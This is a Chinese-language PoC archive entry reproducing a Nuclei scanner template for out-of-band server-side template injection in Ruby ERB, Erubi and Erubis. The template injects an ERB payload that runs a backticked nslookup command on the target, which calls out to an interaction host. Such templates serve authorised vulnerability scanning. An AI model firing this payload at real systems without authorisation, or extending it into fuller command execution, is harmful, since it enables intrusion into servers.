---
title: 'erb-erubi-erubis-oob: Erb OR Erubi OR Erubis - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Erb Erubi Erubis Oob
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/erb-erubi-erubis-oob.yaml
biupoc_url: https://poc.biu.life/ti/rc-oHJ-cSN4pa6Xw2MS7vq7_Wjjn7mkvUNbIvrHJc2QP6pWPplw-jCVF70MImAf3hWNvYJuRqhqXKw4rkldNToINj1MGC_4vzjLZNnRlP_dbAjGDJGAm
references:
- https://s4e.io/tools/erb-erubi-erubis-out-of-band-template-injection-ssti-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/.review-bot
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://github.com/projectdiscovery/nuclei-templates
- https://trustedsec.com/blog/rubyerb-template-injection
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic
---

# erb-erubi-erubis-oob: Erb OR Erubi OR Erubis - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rc-oHJ-cSN4pa6Xw2MS7vq7_Wjjn7mkvUNbIvrHJc2QP6pWPplw-jCVF70MImAf3hWNvYJuRqhqXKw4rkldNToINj1MGC_4vzjLZNnRlP_dbAjGDJGAm) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Erb Erubi Erubis Oob
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: erb-erubi-erubis-oob

info:
  name: Erb OR Erubi OR Erubis - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://rubygems.org/gems/erb
    - https://rubygems.org/gems/erubis
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - '<%25%3d(`nslookup+-type=SRV+{{interactsh-url}}`)%25>'

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a004730450220339e6129262efd8b705181d9c5b9da8b6ac52e70c0b3815bf3f1672bfcff4d07022100be49c15c59d1241bdb873f973f0cebea10b3f7049327cdb3c051c99f2b8034ad:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_erb-erubi-erubis-oob-erb-or-erubi-or-erubis-out-of-band-template-injection.yaml`](../../pocs/2025/2025_erb-erubi-erubis-oob-erb-or-erubi-or-erubis-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/erb-erubi-erubis-oob.yaml
- https://s4e.io/tools/erb-erubi-erubis-out-of-band-template-injection-ssti-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/.review-bot
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://github.com/projectdiscovery/nuclei-templates
- https://trustedsec.com/blog/rubyerb-template-injection
- https://hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://swisskyrepo.github.io/PayloadsAllTheThings/Server%20Side%20Template%20Injection/
- https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic
